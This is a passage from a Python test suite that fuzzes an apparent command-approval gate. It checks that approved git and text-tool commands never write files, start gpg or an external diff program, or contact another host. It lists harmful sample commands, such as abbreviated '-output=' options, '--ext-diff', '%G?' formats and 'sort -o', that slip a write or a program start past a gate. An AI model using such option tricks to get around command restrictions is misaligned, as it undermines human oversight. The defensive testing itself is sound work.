        git("reset", "-q", "--hard", git("hash-object", "-t", "commit", "-w", "--stdin", text=signed).strip())
        (repo / "g").write_text("changed\n")
        return repo, env

    @staticmethod
    def files(root):
        """Every file with its size and time. Git's index is left out: `git status` refreshes that cache."""
        import os
        return {p: (os.lstat(p).st_size, os.lstat(p).st_mtime_ns)
                for d, _, names in os.walk(root) for p in (os.path.join(d, n) for n in names) if not p.endswith("/.git/index")}

    @classmethod
    def fuzz(cls, count, seed, evaluate, extra=()):
        """(approved, [commands that changed a file or started a program])"""
        import shlex
        import shutil
        prefixes = [(p, True) for p in ("git", *cls.OTHER)]
        seen = {tuple(c) for c in cls.commands(count, seed)} | {c if isinstance(c, tuple) else tuple(c.split()) for c in extra}
        approved = [c for c in sorted(seen) if evaluate("W=1; " + shlex.join(c), prefixes)]
        bad, folder = [], None
        for command in approved:
            if folder is None:
                folder = tempfile.mkdtemp()
                repo, env = cls.make_repo(folder)
                before = cls.files(folder)
            # `git diff` starts the repo's own diff program without being asked; the others must not.
            external = {} if command[:2] == ("git", "diff") else {"GIT_EXTERNAL_DIFF": "standin"}
            if command[0] not in ("cd",) and shutil.which(command[0], path=env["PATH"]):
                try:
                    subprocess.run(command, cwd=repo, env={**env, **external}, capture_output=True,
                                   stdin=subprocess.DEVNULL, timeout=5)
                except subprocess.TimeoutExpired:
                    pass
            if cls.files(folder) != before:
                bad.append(shlex.join(command))
                shutil.rmtree(folder)
                folder = None
        if folder:
            shutil.rmtree(folder)
        return approved, bad

    LITERAL = ("git log -q-output=marker -p", "git show -q-output=x", "git blame -l-output=x f",
               "git shortlog -n-output=x HEAD", "git log -q-ext-diff -p")

    def test_nothing_approved_writes_or_starts_a_program(self):
        approved, bad = self.fuzz(1200, 26, load_gate().evaluate, self.LITERAL)
        self.assertGreater(len(approved), 150)
        self.assertEqual({c[1] if c[0] == "git" else c[0] for c in approved}, set(self.GIT) | set(self.OTHER))
        self.assertEqual(bad, [])

    def test_no_approved_format_starts_gpg(self):
        import random
        evaluate = load_gate().evaluate
        formats = self.format_commands(evaluate, ("%", "+", " ", "<(5)", "Cred", "G?", "x25", "h"), 5)
        self.assertGreater(len(formats), 100)
        _, bad = self.fuzz(0, 0, evaluate, random.Random(3).sample(formats, 100))
        self.assertEqual(bad, [])

    def test_the_fuzz_sees_a_write_and_a_started_program(self):
        harmful = ("git log -q-output=new -p", "git log -p --ext-diff", "git log --format=%G?", "git log --format=%+G?",
                   "git log --pretty=named", "sort -o new f", "uniq f new")
        _, bad = self.fuzz(0, 0, lambda command, prefixes: True, harmful + ("git log -p -1",))
        self.assertEqual(sorted(set(harmful) - {b.replace("'", "") for b in bad}), [])
        self.assertNotIn("git log -p -1", bad)


def load_gate(path=GATE):
    import importlib.util
    spec = importlib.util.spec_from_file_location("press1_gate_fuzz", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


if __name__ == "__main__":
    if sys.argv[1:2] == ["--fuzz-formats"]:
        gate = load_gate(sys.argv[2] if len(sys.argv) > 2 else GATE)
        formats = OptionFuzz.format_commands(gate.evaluate, ("%", "+", "-", " ", "<(5)", "Cred", "G?", "x25", "h"), 5)
        import random
        ok, harm = OptionFuzz.fuzz(0, 0, gate.evaluate, random.Random(1).sample(formats, min(len(formats), 3000)))
        print(f"{len(formats)} approved formats with a G, {len(ok)} commands run, {len(harm)} started a program", harm[:8])
        sys.exit(bool(harm))
    if sys.argv[1:2] == ["--fuzz-gh"]:
        gate = load_gate(sys.argv[3] if len(sys.argv) > 3 else GATE)
        ok, elsewhere, _ = GhFuzz.fuzz([*GhFuzz.ORDINARY, *GhFuzz.commands(int(sys.argv[2]), 1)], gate.evaluate)
        print(f"{sys.argv[2]} generated, {len(ok)} approved, {len(elsewhere)} asked another host", elsewhere[:8])
        sys.exit(bool(elsewhere))
    if sys.argv[1:2] == ["--fuzz-options"]:
        gate = load_gate(sys.argv[3] if len(sys.argv) > 3 else GATE)
        ok, harm = OptionFuzz.fuzz(int(sys.argv[2]), 1, gate.evaluate, OptionFuzz.LITERAL)
        print(f"{sys.argv[2]} generated, {len(ok)} approved, {len(harm)} wrote a file or started a program", harm[:15])
        sys.exit(bool(harm))
    if sys.argv[1:2] == ["--fuzz"]:
        gate = load_gate(sys.argv[3] if len(sys.argv) > 3 else GATE)
        ok, ran = HiddenCommandFuzz.fuzz(int(sys.argv[2]), 1, gate.evaluate)
        print(f"{sys.argv[2]} generated, {len(ok)} approved, {len(ran)} ran the marker", ran[:10])
        sys.exit(bool(ran))
    unittest.main()
